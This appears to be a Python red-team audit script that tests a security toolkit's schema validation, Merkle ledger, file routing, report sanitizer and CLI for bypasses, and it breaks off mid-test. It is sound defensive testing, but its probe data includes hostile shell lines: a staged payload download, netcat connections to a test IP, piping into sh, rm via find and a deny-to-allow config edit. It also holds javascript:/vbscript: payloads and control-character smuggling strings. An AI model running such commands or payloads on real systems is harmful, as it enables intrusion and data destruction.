#!/usr/bin/python3 -I
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Read-Only Red-Team Wargame — Round 3 (Final Convergence Audit).

Law 4 (Read-Only Separation), Law 5 (Root-Cause Generalization), and Law 5b:
- Zero edits to HearthAV/, wargame_r1.py, wargame_r2.py, or R1/R2 reports/logs.
- 30 brand-new unseen adversarial generalization probes across F1-F6.
- 6 brand-new minimal-pair benign twins (F3) + 4 benign controls (10 total).
- Triple AM-67 disjointness proof vs dev corpus, wargame_r1.py, and wargame_r2.py.
- Cumulative Good-Turing & Chao1 across R1 + R2 + R3.
- Strictly RFC 2606 (*.example) and RFC 5737 (TEST-NET). Zero untrusted execution.

Usage:
    python3 research/auditing-methods/redteam/wargame_r3.py --out /out/r3_results.json
"""
from __future__ import annotations

import argparse
import ast
from collections import Counter
import datetime as _dt
import hashlib
import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import time
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
TOOLS_DIR = REPO_ROOT / "HearthAV" / "tools"
CLI_PATH = TOOLS_DIR / "hearthaudit.py"
CORPUS_PATH = REPO_ROOT / "research" / "auditing-methods" / "corpus" / "am1_auditing_corpus.json"
REDTEAM_DIR = Path(__file__).resolve().parent
R1_SCRIPT_PATH = REDTEAM_DIR / "wargame_r1.py"
R2_SCRIPT_PATH = REDTEAM_DIR / "wargame_r2.py"
R1_RESULTS_PATH = REDTEAM_DIR / "r1_kvm" / "r1_results.json"
R2_RESULTS_PATH = REDTEAM_DIR / "r2_kvm" / "r2_results.json"

if str(TOOLS_DIR) not in sys.path:
    sys.path.insert(0, str(TOOLS_DIR))

from audit_lab import ledger, meta_audit, runner, schema, stats  # noqa: E402
from arch import cirs_router  # noqa: E402

_HEX_LOWER = "e" * 64
_HEX_SHA = "f" * 64


def _cp95_two(k: int, n: int) -> list[float]:
    if n <= 0:
        return [0.0, 1.0]
    lo, hi = stats.clopper_pearson_ci(k, n, alpha=0.05, one_sided=False)
    return [round(lo, 6), round(hi, 6)]


def _canonical_json(obj: Any) -> str:
    return json.dumps(obj, sort_keys=True, separators=(",", ":"), ensure_ascii=True, allow_nan=False)


def _valid_entry(
    mid: str,
    cat_map: dict[str, dict[str, Any]],
    *,
    value: float = 1.0,
    ci_low: float | None = None,
    ci_high: float | None = None,
    epistemic_u: float = 0.05,
    sample_size: int = 100,
    target_pass: bool = True,
    veto_pass: bool = True,
    oracle_trust_boundary: str | None = None,
    external_study_attestation: dict[str, Any] | None = None,
) -> dict[str, Any]:
    m = cat_map[mid]
    lo = value if ci_low is None else ci_low
    hi = value if ci_high is None else ci_high
    entry: dict[str, Any] = {
        "id": mid,
        "domain_id": m["domain_id"],
        "oracle_id": f"rt3_oracle_{mid.lower()}",
        "oracle_trust_boundary": oracle_trust_boundary or m["oracle_trust_boundary"],
        "falsifier_h0": m["null_hypothesis"],
        "sample_size": sample_size,
        "value": value,
        "ci_low": lo,
        "ci_high": hi,
        "epistemic_u": epistemic_u,
        "is_veto": m["is_veto"],
        "target_pass": target_pass,
        "veto_pass": veto_pass,
        "reproducibility_hash": hashlib.sha256(f"rt3-{mid}".encode()).hexdigest(),
    }
    if external_study_attestation is not None:
        entry["external_study_attestation"] = external_study_attestation
    return entry


def _wrap_bundle(bid: str, entries: list[dict[str, Any]]) -> dict[str, Any]:
    return {
        "schema_version": 1,
        "bundle_id": bid,
        "reproducibility_hash": hashlib.sha256(bid.encode()).hexdigest(),
        "metrics": entries,
    }


def _record_finding(
    findings: list[dict[str, Any]],
    finding_id: str,
    finding_class: str,
    severity: str,
    surface: str,
    detail: str,
) -> None:
    findings.append({
        "id": finding_id,
        "class": finding_class,
        "severity": severity,
        "surface": surface,
        "detail": detail,
    })


def _make_signed_ledger_record(
    seq: int,
    ts_utc: str,
    prev_hash: str,
    prev_leaves: list[str],
    *,
    bundle_id: str = "rt3-bundle",
    bundle_sha256: str = _HEX_LOWER,
    git_sha: str = "0123456789abcdef",
    tier: str = "S1",
    metrics_snapshot: dict[str, Any] | None = None,
) -> tuple[dict[str, Any], list[str]]:
    rec: dict[str, Any] = {
        "seq": seq,
        "ts_utc": ts_utc,
        "git_sha": git_sha,
        "bundle_id": bundle_id,
        "bundle_sha256": bundle_sha256,
        "tier": tier,
        "metrics_snapshot": {} if metrics_snapshot is None else dict(metrics_snapshot),
        "prev_hash": prev_hash,
    }
    eh = ledger._entry_digest(rec)
    leaves = prev_leaves + [eh]
    rec["entry_hash"] = eh
    rec["merkle_root"] = ledger.compute_merkle_root(leaves)
    return rec, leaves


def _ref_rfc6962_merkle(leaves: list[str]) -> str:
    """Independent RFC 6962 / Crosby-Wallach odd-node promotion reference."""
    if not leaves:
        return hashlib.sha256(b"").hexdigest()
    level = [hashlib.sha256(b"\x00" + leaf.encode("utf-8")).digest() for leaf in leaves]
    while len(level) > 1:
        nxt: list[bytes] = []
        i = 0
        while i < len(level):
            if i + 1 < len(level):
                nxt.append(hashlib.sha256(b"\x01" + level[i] + level[i + 1]).digest())
                i += 2
            else:
                nxt.append(level[i])
                i += 1
        level = nxt
    return level[0].hex()


def _run_cli(args: list[str], env_extra: dict[str, str] | None = None) -> subprocess.CompletedProcess[str]:
    env = os.environ.copy()
    if env_extra:
        env.update(env_extra)
    return subprocess.run(
        [sys.executable, "-I", str(CLI_PATH), *args],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
        timeout=30,
        env=env,
        check=False,
    )


# ---------------------------------------------------------------------------
# F1: Schema & Axiom Boundary Probes
# ---------------------------------------------------------------------------
def run_f1(catalog: dict[str, Any], findings: list[dict[str, Any]]) -> dict[str, Any]:
    cat_map = {m["id"]: m for m in catalog["metrics"]}
    adv: list[dict[str, Any]] = []
    benign: list[dict[str, Any]] = []
    today_iso = _dt.datetime.now(_dt.timezone.utc).date().isoformat()

    def add_adv(pid: str, caught: bool, fid: str, fclass: str, sev: str, detail: str) -> None:
        adv.append({"id": pid, "caught": caught, "detail": detail})
        if not caught:
            _record_finding(findings, fid, fclass, sev, "F1", detail)

    valid_att = {
        "study_id": "ext-study-rt3",
        "method": "blinded-human-eval",
        "completed_date": today_iso,
        "reviewer": "alice.reviewer",
        "artifact_sha256": _HEX_SHA,
    }

    # 1. Nested duplicate JSON key inside external_study_attestation
    dup_att_json = json.dumps(_wrap_bundle("rt3-dup-att", [
        _valid_entry("AM-11", cat_map, value=0.92, ci_low=0.88, ci_high=0.95, epistemic_u=0.10,
                     external_study_attestation=valid_att),
    ]))
    target_snippet = '"reviewer": "alice.reviewer"'
    injected_json = dup_att_json.replace(
        target_snippet, '"reviewer": "evil", "reviewer": "alice.reviewer"', 1
    )
    assert injected_json != dup_att_json
    try:
        schema.parse_bounded_json_text(injected_json, max_depth=32)
        dup_caught = False
        dup_detail = "nested duplicate key in external_study_attestation accepted"
    except ValueError as exc:
        dup_caught = True
        dup_detail = f"rejected: {exc}"
    add_adv(
        "f1_nested_dup_key_attestation", dup_caught,
        "RC3-01", "duplicate_json_key_smuggling", "HIGH", dup_detail,
    )

    # 2. NBSP (\u00a0) in bundle_id
    b_nbsp_id = _wrap_bundle("rt3\u00a0clean", [_valid_entry("AM-02", cat_map, value=0.95, ci_low=0.92, ci_high=0.98)])
    e_nbsp_id = schema.validate_evidence_bundle(b_nbsp_id, catalog, strict_external=True)
    add_adv(
        "f1_nbsp_bundle_id", bool(e_nbsp_id),
        "RC3-02", "confusable_whitespace_identifier", "MEDIUM",
        f"bundle_id='rt3\\u00a0clean' rejected={bool(e_nbsp_id)} errs={e_nbsp_id}",
    )

    # 3. NBSP (\u00a0) in external_study_attestation.reviewer
    att_nbsp = dict(valid_att, reviewer="alice\u00a0bob")
    b_nbsp_rev = _wrap_bundle("rt3-nbsp-rev", [
        _valid_entry("AM-11", cat_map, value=0.92, ci_low=0.88, ci_high=0.95, epistemic_u=0.10,
                     external_study_attestation=att_nbsp),
    ])
    e_nbsp_rev = schema.validate_evidence_bundle(b_nbsp_rev, catalog, strict_external=True)
    add_adv(
        "f1_nbsp_reviewer", bool(e_nbsp_rev),
        "RC3-03", "confusable_whitespace_identifier", "LOW",
        f"reviewer='alice\\u00a0bob' rejected={bool(e_nbsp_rev)} errs={e_nbsp_rev}",
    )

    # 4. Non-ASCII Arabic-Indic digits in completed_date
    att_ar_digits = dict(valid_att, completed_date="\u0662\u0660\u0662\u0665-01-01")
    b_ar = _wrap_bundle("rt3-ar-date", [
        _valid_entry("AM-11", cat_map, value=0.92, ci_low=0.88, ci_high=0.95, epistemic_u=0.10,
                     external_study_attestation=att_ar_digits),
    ])
    e_ar = schema.validate_evidence_bundle(b_ar, catalog, strict_external=True)
    add_adv(
        "f1_non_ascii_digits_date", bool(e_ar),
        "RC3-04", "non_ascii_digit_date_bypass", "MEDIUM",
        f"completed_date Arabic-Indic digits rejected={bool(e_ar)} errs={e_ar}",
    )

    # 5. AM-13 ci_high=0.050001 boundary contradiction (floor <= 0.05)
    b_am13 = _wrap_bundle("rt3-am13-edge", [
        _valid_entry("AM-13", cat_map, value=0.04, ci_low=0.01, ci_high=0.050001,
                     epistemic_u=0.05, sample_size=500, target_pass=True, veto_pass=True),
    ])
    e_am13 = schema.validate_evidence_bundle(b_am13, catalog, strict_external=True)
    add_adv(
        "f1_am13_ci_high_boundary", bool(e_am13),
        "RC3-05", "veto_floor_boundary_bypass", "HIGH",
        f"AM-13 ci_high=0.050001 veto_pass=True rejected={bool(e_am13)} errs={e_am13}",
    )

    # 6. AM-08 negative value -0.001 (units: fraction [0,1]) with veto_pass=True
    b_am08_neg = _wrap_bundle("rt3-am08-neg", [
        _valid_entry("AM-08", cat_map, value=-0.001, ci_low=-0.002, ci_high=0.0,
                     epistemic_u=0.05, sample_size=100, target_pass=True, veto_pass=True),
    ])
    e_am08_neg = schema.validate_evidence_bundle(b_am08_neg, catalog, strict_external=True)
    add_adv(
        "f1_am08_negative_value_veto_pass", bool(e_am08_neg),
        "RC3-06", "negative_fraction_point_zero_bypass", "MEDIUM",
        f"AM-08 (fraction [0,1]) value=-0.001 ci_low=-0.002 ci_high=0.0 veto_pass=True rejected={bool(e_am08_neg)} errs={e_am08_neg}",
    )

    # Benign control: valid bundle with clean external_study_attestation
    b_ok = _wrap_bundle("rt3-clean-att", [
        _valid_entry("AM-11", cat_map, value=0.92, ci_low=0.88, ci_high=0.95, epistemic_u=0.10,
                     external_study_attestation=valid_att),
    ])
    e_ok = schema.validate_evidence_bundle(b_ok, catalog, strict_external=True)
    benign.append({
        "id": "f1_b01_clean_attestation_bundle",
        "false_positive": bool(e_ok),
        "errors": e_ok,
    })

    caught = sum(1 for c in adv if c["caught"])
    fps = sum(1 for b in benign if b["false_positive"])
    return {
        "surface": "F1",
        "title": "Schema & Axiom Boundary Probes",
        "adv_caught": caught,
        "adv_total": len(adv),
        "adv_ci95": _cp95_two(caught, len(adv)),
        "benign_fp": fps,
        "benign_total": len(benign),
        "benign_ci95": _cp95_two(fps, len(benign)),
        "adv_cases": adv,
        "benign_cases": benign,
    }


# ---------------------------------------------------------------------------
# F2: RFC 6962 Merkle & SAV-Audit Ledger Probes
# ---------------------------------------------------------------------------
def run_f2(catalog: dict[str, Any], findings: list[dict[str, Any]]) -> dict[str, Any]:
    cat_map = {m["id"]: m for m in catalog["metrics"]}
    adv: list[dict[str, Any]] = []
    benign: list[dict[str, Any]] = []

    def add_adv(pid: str, caught: bool, fid: str, fclass: str, sev: str, detail: str) -> None:
        adv.append({"id": pid, "caught": caught, "detail": detail})
        if not caught:
            _record_finding(findings, fid, fclass, sev, "F2", detail)

    # 1. 9-leaf Merkle odd-node promotion consistency
    l9 = [f"leaf-{i:02d}" for i in range(9)]
    r9_got = ledger.compute_merkle_root(l9)
    r9_ref = _ref_rfc6962_merkle(l9)
    r9_dup = ledger.compute_merkle_root(l9 + [l9[-1]])
    ok9 = (r9_got == r9_ref) and (r9_got != r9_dup)
    add_adv(
        "f2_merkle_9_leaves_rfc6962", ok9,
        "RC3-07", "merkle_odd_leaf_promotion", "HIGH",
        f"match_ref={r9_got == r9_ref} distinct_from_dup={r9_got != r9_dup}",
    )

    # 2. 11-leaf Merkle odd-node promotion consistency
    l11 = [f"leaf-{i:02d}" for i in range(11)]
    r11_got = ledger.compute_merkle_root(l11)
    r11_ref = _ref_rfc6962_merkle(l11)
    r11_dup = ledger.compute_merkle_root(l11 + [l11[-1]])
    ok11 = (r11_got == r11_ref) and (r11_got != r11_dup)
    add_adv(
        "f2_merkle_11_leaves_rfc6962", ok11,
        "RC3-08", "merkle_odd_leaf_promotion", "HIGH",
        f"match_ref={r11_got == r11_ref} distinct_from_dup={r11_got != r11_dup}",
    )

    good_bundle = _wrap_bundle("rt3-good-bundle", [
        _valid_entry("AM-02", cat_map, value=0.95, ci_low=0.92, ci_high=0.98),
    ])

    with tempfile.TemporaryDirectory(prefix="rt3_f2_") as tmp_s:
        tmp = Path(tmp_s)

        # 3. Uppercase git_sha rejected by both verify_ledger and append_entry
        l_up = tmp / "upper_sha.jsonl"
        r_up, _ = _make_signed_ledger_record(
            0, "2026-12-28T00:00:00Z", ledger.GENESIS_HASH, [], git_sha="ABCDEF0123456789"
        )
        l_up.write_text(_canonical_json(r_up) + "\n", encoding="utf-8")
        v_up = ledger.verify_ledger(l_up)
        l_up_app = tmp / "upper_sha_app.jsonl"
        try:
            ledger.append_entry(l_up_app, good_bundle, git_sha="ABCDEF0123456789")
            app_refused = False
        except ValueError:
            app_refused = True
        add_adv(
            "f2_uppercase_git_sha", (not v_up["valid"]) and app_refused,
            "RC3-09", "ledger_uppercase_git_sha", "MEDIUM",
            f"verify_rejected={not v_up['valid']} append_refused={app_refused}",
        )

        # 4. metrics_snapshot with bool True/False
        l_bool = tmp / "bool_snap.jsonl"
        r_bool, _ = _make_signed_ledger_record(
            0, "2026-12-28T00:00:00Z", ledger.GENESIS_HASH, [],
            metrics_snapshot={"AM-02": True, "AM-06": False},
        )
        l_bool.write_text(_canonical_json(r_bool) + "\n", encoding="utf-8")
        v_bool = ledger.verify_ledger(l_bool)
        add_adv(
            "f2_metrics_snapshot_bool", not v_bool["valid"],
            "RC3-10", "ledger_bool_snapshot_value", "HIGH",
            f"bool metrics_snapshot rejected={not v_bool['valid']} errs={v_bool['errors']}",
        )

        # 5. Tampered entry_hash in middle of 10-entry chain
        l_10 = tmp / "chain_10.jsonl"
        recs_10: list[dict[str, Any]] = []
        leaves_10: list[str] = []
        prev = ledger.GENESIS_HASH
        for i in range(10):
            rec, leaves_10 = _make_signed_ledger_record(
                i, f"2026-12-28T00:{i:02d}:00Z", prev, leaves_10,
                metrics_snapshot={"AM-02": 0.95},
            )
            prev = rec["entry_hash"]
            recs_10.append(rec)
        l_10.write_text("\n".join(_canonical_json(r) for r in recs_10) + "\n", encoding="utf-8")
        v_10_ok = ledger.verify_ledger(l_10)
        benign.append({
            "id": "f2_b01_valid_10_entry_chain",
            "false_positive": not v_10_ok["valid"],
            "errors": v_10_ok["errors"],
        })

        tampered = [dict(r) for r in recs_10]
        orig_h = tampered[5]["entry_hash"]
        tampered[5]["entry_hash"] = ("0" if orig_h[0] != "0" else "1") + orig_h[1:]
        l_10_bad = tmp / "chain_10_tampered.jsonl"
        l_10_bad.write_text("\n".join(_canonical_json(r) for r in tampered) + "\n", encoding="utf-8")
        v_10_bad = ledger.verify_ledger(l_10_bad)
        has_line5 = any("line 5:" in e for e in v_10_bad["errors"])
        add_adv(
            "f2_tampered_middle_10_entry_chain", (not v_10_bad["valid"]) and has_line5,
            "RC3-11", "ledger_mid_chain_tamper_missed", "CRITICAL",
            f"rejected={not v_10_bad['valid']} line5_flagged={has_line5} n_errs={len(v_10_bad['errors'])}",
        )

        # 6. append_entry to FIFO must refuse without hanging
        fifo_path = tmp / "pipe.jsonl"
        os.mkfifo(os.fspath(fifo_path))
        try:
            ledger.append_entry(fifo_path, good_bundle)
            fifo_refused = False
            fifo_detail = "append_entry succeeded on FIFO"
        except (ValueError, OSError) as exc:
            fifo_refused = True
            fifo_detail = f"refused: {exc}"
        add_adv(
            "f2_append_fifo_refused", fifo_refused,
            "RC3-12", "ledger_fifo_append_accepted", "HIGH", fifo_detail,
        )

        # 7. append_entry into a symlinked parent directory (link_dir -> real_dir)
        real_dir = tmp / "real_dir"
        real_dir.mkdir()
        link_dir = tmp / "link_dir"
        os.symlink(os.fspath(real_dir), os.fspath(link_dir))
        try:
            ledger.append_entry(link_dir / "ledger.jsonl", good_bundle)
            symdir_refused = False
            symdir_detail = (
                "append_entry followed symlinked parent directory 'link_dir' -> 'real_dir' "
                f"(target_exists={(real_dir / 'ledger.jsonl').exists()}); "
                "path.is_symlink() checks only the leaf, not ancestor directories"
            )
        except (ValueError, OSError) as exc:
            symdir_refused = True
            symdir_detail = f"refused symlink parent dir: {exc}"
        add_adv(
            "f2_append_symlink_parent_dir", symdir_refused,
            "RC3-13", "ledger_symlink_parent_dir_traversal", "LOW", symdir_detail,
        )

    caught = sum(1 for c in adv if c["caught"])
    fps = sum(1 for b in benign if b["false_positive"])
    return {
        "surface": "F2",
        "title": "RFC 6962 Merkle & SAV-Audit Ledger Probes",
        "adv_caught": caught,
        "adv_total": len(adv),
        "adv_ci95": _cp95_two(caught, len(adv)),
        "benign_fp": fps,
        "benign_total": len(benign),
        "benign_ci95": _cp95_two(fps, len(benign)),
        "adv_cases": adv,
        "benign_cases": benign,
    }


# ---------------------------------------------------------------------------
# F3: D12 Meta-Audit — 4 New Obfuscated Leaks + 6 New Minimal-Pair Benign Twins
# ---------------------------------------------------------------------------
_R3_LEAK_PAIRS: list[tuple[str, str, str]] = [
    (
        "f3_l01_wget_long_flags",
        "wget -qO /var/tmp/stage.bin https://cdn.example/stage.bin && chmod 700 /var/tmp/stage.bin",
        "wget --quiet --output-document /var/tmp/stage.bin https://cdn.example/stage.bin && chmod 700 /var/tmp/stage.bin",
    ),
    (
        "f3_l02_mixed_cyr_greek_ascii_rename",
        "def fetch_blob(endpoint_id):\n    chunk_data = pull_item(endpoint_id)\n    return decode_hex(chunk_data)\n",
        "def f\u0435tch_bl\u03bfb(target_\u03b9d):\n    buf_\u0445 = pull_item(target_\u03b9d)\n    return decode_hex(buf_\u0445)\n",
    ),
    (
        "f3_l03_inline_colon_noop_multiline",
        "mkdir -p /var/tmp/drop\ncd /var/tmp/drop && nc -nv 203.0.113.42 4444\n",
        "mkdir -p /var/tmp/drop\n: keepalive step\ncd /var/tmp/drop && : nop && nc -nv 203.0.113.42 4444\n",
    ),
    (
        "f3_l04_reordered_compound_and",
        "export MODE=fast && cd /var/tmp/work && tar -czf /tmp/out.tgz ./notes && rm -f /tmp/lock.pid",
        "rm -f /tmp/lock.pid && tar -czf /tmp/out.tgz ./notes && export MODE=fast && cd /var/tmp/work",
    ),
]

_R3_MINIMAL_PAIR_TWINS: list[tuple[str, str, str]] = [
    (
        "f3_t01_rsync_dryrun_vs_rsh_exec",
        "rsync -av --dry-run ./src/ user@sync.example:/srv/src/",
        "rsync -av -e 'sh -c id' ./src/ user@sync.example:/srv/src/",
    ),
    (
        "f3_t02_ssh_batch_vs_proxycommand",
        "ssh -o BatchMode=yes ops@node.example uptime",
        "ssh -o ProxyCommand='nc 192.0.2.9 22' ops@node.example uptime",
    ),
    (
        "f3_t03_find_print_vs_exec_rm",
        "find /var/log/svc -maxdepth 2 -name '*.log' -print",
        "find /var/log/svc -maxdepth 2 -name '*.log' -exec rm -f {} ;",
    ),
    (
        "f3_t04_helm_template_vs_post_renderer",
        "helm template web ./charts/web --values values.yaml",
        "helm template web ./charts/web --post-renderer /var/tmp/hook.sh",
    ),
    (
        "f3_t05_gzip_head_vs_pipe_sh",
        "gzip -dc /var/tmp/notes.txt.gz | head -n 20",
        "gzip -dc /var/tmp/notes.txt.gz | sh",
    ),
    (
        "f3_t06_sed_print_vs_inplace_edit",
        "sed -n '1,20p' /srv/cfg/app.conf",
        "sed -i -e 's/deny/allow/g' /srv/cfg/app.conf",
    ),
]


def run_f3(findings: list[dict[str, Any]]) -> dict[str, Any]:
    adv: list[dict[str, Any]] = []
    benign: list[dict[str, Any]] = []

    def add_adv(pid: str, caught: bool, fid: str, fclass: str, sev: str, detail: str) -> None:
        adv.append({"id": pid, "caught": caught, "detail": detail})
        if not caught:
            _record_finding(findings, fid, fclass, sev, "F3", detail)

    for cid, src, mut in _R3_LEAK_PAIRS:
        res = meta_audit.audit_corpus_disjointness(
            [{"id": f"{cid}_src", "text": src}],
            [{"id": f"{cid}_mut", "text": mut}],
            jaccard_threshold=0.80,
            mode="h4b_structural",
        )
        caught = res["near_duplicate_count"] >= 1
        add_adv(
            cid, caught,
            f"RC3-F3-{cid}", "minhash_obfuscation_evasion", "MEDIUM",
            f"max_jaccard={res['max_jaccard']} guards={res['minimal_pair_guards_triggered']} near={res['near_duplicate_count']}",
        )

    for tid, b_txt, a_txt in _R3_MINIMAL_PAIR_TWINS:
        res = meta_audit.audit_corpus_disjointness(
            [{"id": f"{tid}_benign", "text": b_txt}],
            [{"id": f"{tid}_adv", "text": a_txt}],
            jaccard_threshold=0.80,
            mode="h4b_structural",
        )
        fp = (res["near_duplicate_count"] > 0) or (res["exact_sha256_overlaps"] > 0)
        benign.append({
            "id": tid,
            "false_positive": fp,
            "max_jaccard": res["max_jaccard"],
            "guards_triggered": res["minimal_pair_guards_triggered"],
        })

    caught = sum(1 for c in adv if c["caught"])
    fps = sum(1 for b in benign if b["false_positive"])
    return {
        "surface": "F3",
        "title": "D12 Meta-Audit (4 Obfuscated Leaks + 6 Minimal-Pair Twins)",
        "adv_caught": caught,
        "adv_total": len(adv),
        "adv_ci95": _cp95_two(caught, len(adv)),
        "benign_fp": fps,
        "benign_total": len(benign),
        "benign_ci95": _cp95_two(fps, len(benign)),
        "adv_cases": adv,
        "benign_cases": benign,
    }


# ---------------------------------------------------------------------------
# F4: CIRS Routing Control-Char & Critical Crate Probes
# ---------------------------------------------------------------------------
def run_f4(findings: list[dict[str, Any]]) -> dict[str, Any]:
    adv: list[dict[str, Any]] = []
    benign: list[dict[str, Any]] = []
    graph = runner._load_graph_safe(REPO_ROOT)
    manifest = cirs_router.load_manifest_safe(REPO_ROOT, graph)

    def add_adv(pid: str, caught: bool, fid: str, fclass: str, sev: str, detail: str) -> None:
        adv.append({"id": pid, "caught": caught, "detail": detail})
        if not caught:
            _record_finding(findings, fid, fclass, sev, "F4", detail)

    cases = [
        ("f4_vtab_smuggle", "HearthAV/docs/a.md\x0bHearthAV/core/bpf/sensor.bpf.c", "RC3-14", "cirs_ctrl_char_smuggling", "CRITICAL"),
        ("f4_ff_smuggle", "HearthAV/docs/a.md\x0cHearthAV/core/bpf/sensor.bpf.c", "RC3-15", "cirs_ctrl_char_smuggling", "CRITICAL"),
        ("f4_esc_smuggle", "HearthAV/docs/a.md\x1bHearthAV/core/bpf/sensor.bpf.c", "RC3-16", "cirs_ctrl_char_smuggling", "CRITICAL"),
        ("f4_del_smuggle", "HearthAV/docs/a.md\x7fHearthAV/core/bpf/sensor.bpf.c", "RC3-17", "cirs_ctrl_char_smuggling", "CRITICAL"),
        ("f4_hearth_policy_crate", "HearthAV/core/crates/hearth-policy/src/lib.rs", "RC3-18", "cirs_critical_crate_below_tier3", "HIGH"),
        ("f4_hearth_abi_crate", "HearthAV/core/crates/hearth-abi/src/lib.rs", "RC3-19", "cirs_critical_crate_below_tier3", "HIGH"),
    ]
    for cid, path_str, fid, fclass, sev in cases:
        res_run = runner.select_domains_for_diff([path_str], REPO_ROOT)
        res_raw = cirs_router.route_files([path_str], graph, manifest=manifest, repo_root=REPO_ROOT)
        ok = (int(res_run["tier"]) == 3) and (int(res_raw["tier"]) == 3)
        add_adv(
            cid, ok, fid, fclass, sev,
            f"runner_tier={res_run['tier']} router_tier={res_raw['tier']} domains={res_run['selected_domains']}",
        )

    res_doc = runner.select_domains_for_diff(["HearthAV/docs/README.md"], REPO_ROOT)
    benign.append({
        "id": "f4_b01_clean_readme",
        "false_positive": int(res_doc["tier"]) != 0,
        "tier": res_doc["tier"],
    })

    caught = sum(1 for c in adv if c["caught"])
    fps = sum(1 for b in benign if b["false_positive"])
    return {
        "surface": "F4",
        "title": "CIRS Routing (Control Chars & Critical Crates)",
        "adv_caught": caught,
        "adv_total": len(adv),
        "adv_ci95": _cp95_two(caught, len(adv)),
        "benign_fp": fps,
        "benign_total": len(benign),
        "benign_ci95": _cp95_two(fps, len(benign)),
        "adv_cases": adv,
        "benign_cases": benign,
    }


# ---------------------------------------------------------------------------
# F5: elder-report Sanitization Probes
# ---------------------------------------------------------------------------
def run_f5(findings: list[dict[str, Any]]) -> dict[str, Any]:
    adv: list[dict[str, Any]] = []
    benign: list[dict[str, Any]] = []

    def add_adv(pid: str, caught: bool, fid: str, fclass: str, sev: str, detail: str) -> None:
        adv.append({"id": pid, "caught": caught, "detail": detail})
        if not caught:
            _record_finding(findings, fid, fclass, sev, "F5", detail)

    def render_note(note: str) -> str:
        bundle = {
            "bundle_id": "rt3-elder-test",
            "tier": "S1",
            "automated_scope_verdict": "PASS",
            "global_72_verdict": "INCONCLUSIVE",
            "measured_count": 10,
            "total_metrics": 72,
            "metrics": [{
                "id": "AM-38",
                "epistemic_u": 0.1,
                "veto_pass": True,
                "target_pass": True,
                "evidence_note": note,
            }],
        }
        return runner.render_elder_report(bundle)

    # 1. Double-escaped ANSI
    md1 = render_note("\x1b\x1b[31mFAKE_OK\x1b[0m \x1b[\x1b[1;32mHI\x1b[0m")
    ok1 = ("\x1b" not in md1) and ("[31m" not in md1) and ("[1;32m" not in md1) and ("[0m" not in md1)
    add_adv(
        "f5_double_escaped_ansi", ok1,
        "RC3-20", "elder_report_double_ansi_leak", "MEDIUM",
        f"clean={ok1} snippet={repr(md1[md1.find('System service'):md1.find('System service')+100])}",
    )

    # 2. Nested Markdown image inside HTML tag
    md2 = render_note('<div><a href="javascript:alert(1)">![x](https://evil.example/p.png)</a></div>')
    ok2 = (
        "<div" not in md2.lower()
        and "<a " not in md2.lower()
        and "javascript:" not in md2.lower()
        and "![" not in md2
    )
    add_adv(
        "f5_nested_md_img_in_html", ok2,
        "RC3-21", "elder_report_nested_html_md_leak", "HIGH",
        f"clean={ok2} snippet={repr(md2[md2.find('System service'):md2.find('System service')+140])}",
    )

    # 3. Mixed-case vbscript: URI (note _sanitize_md_text escapes [ and ] to &#91;/&#93;)
    md3 = render_note("click here VbScRiPt:msgbox(1)")
    ok3 = ("vbscript:" not in md3.lower()) and (
        "[blocked-scheme]:" in md3 or "&#91;blocked-scheme&#93;:" in md3
    )
    add_adv(
        "f5_vbscript_mixed_case", ok3,
        "RC3-22", "elder_report_vbscript_uri_leak", "HIGH",
        f"clean={ok3} snippet={repr(md3[md3.find('System service'):md3.find('System service')+100])}",
    )

    # 4. 16 KiB unterminated DCS 0x90 bomb
    t0 = time.perf_counter()
    md4 = render_note("\x90" + ("A" * 16384) + "TAIL_CHECK")
    elapsed_ms = (time.perf_counter() - t0) * 1000.0
    ok4 = ("\x90" not in md4) and ("A" * 100 not in md4) and (elapsed_ms < 1000.0)
    has_0x90 = "\x90" in md4
    add_adv(
        "f5_16kib_unterminated_dcs_0x90", ok4,
        "RC3-23", "elder_report_dcs_bomb_bypass", "HIGH",
        f"clean={ok4} elapsed_ms={elapsed_ms:.3f} has_0x90={has_0x90}",
    )

    # Benign control
    md_ok = render_note("All 12 local checks finished normally.")
    benign.append({
        "id": "f5_b01_plain_elder_note",
        "false_positive": ("All 12 local checks finished normally." not in md_ok) or ("[blocked-scheme]:" in md_ok),
    })

    caught = sum(1 for c in adv if c["caught"])
    fps = sum(1 for b in benign if b["false_positive"])
    return {
        "surface": "F5",
        "title": "elder-report Sanitization Probes",
        "adv_caught": caught,
        "adv_total": len(adv),
        "adv_ci95": _cp95_two(caught, len(adv)),
        "benign_fp": fps,
        "benign_total": len(benign),
        "benign_ci95": _cp95_two(fps, len(benign)),
        "adv_cases": adv,
        "benign_cases": benign,
    }


# ---------------------------------------------------------------------------
# F6: hearthaudit.py CLI Contract Edge Cases
# ---------------------------------------------------------------------------
def run_f6(findings: list[dict[str, Any]]) -> dict[str, Any]:
    adv: list[dict[str, Any]] = []

    def add_adv(pid: str, caught: bool, fid: str, fclass: str, sev: str, detail: str) -> None:
        adv.append({"id": pid, "caught": caught, "detail": detail})
        if not caught:
            _record_finding(findings, fid, fclass, sev, "F6", detail)

    with tempfile.TemporaryDirectory(prefix="rt3_f6_") as tmp_s:
        tmp = Path(tmp_s)

        # 1. run --domains D1,D99 (must exit 1)
        p1 = _run_cli(["run", "--tier", "S0", "--domains", "D1,D99", "--json"])
        add_adv(
            "f6_run_domains_d1_d99", p1.returncode == 1,
            "RC3-24", "cli_unknown_domain_accepted", "MEDIUM",
            f"rc={p1.returncode} stderr={p1.stderr.strip()[:160]}",
        )

        # 2. verify-bundle on non-object JSON array [1,2,3] (must exit 1)
        arr_path = tmp / "array.json"
        arr_path.write_text("[1,2,3]\n", encoding="utf-8")
        p2 = _run_cli(["verify-bundle", str(arr_path), "--json"])
        add_adv(
            "f6_verify_bundle_json_array", p2.returncode == 1,
            "RC3-25", "cli_non_object_bundle_accepted", "MEDIUM",
            f"rc={p2.returncode} stderr={p2.stderr.strip()[:160]}",
        )

        # 3. ledger verify on truncated 5-byte JSONL (must exit 1)
        trunc_path = tmp / "trunc.jsonl"
        trunc_path.write_bytes(b'{"se\n')
        assert trunc_path.stat().st_size == 5
        p3 = _run_cli(["ledger", "verify", "--path", str(trunc_path), "--json"])
        add_adv(
            "f6_ledger_verify_truncated_5b", p3.returncode == 1,
            "RC3-26", "cli_truncated_ledger_accepted", "HIGH",
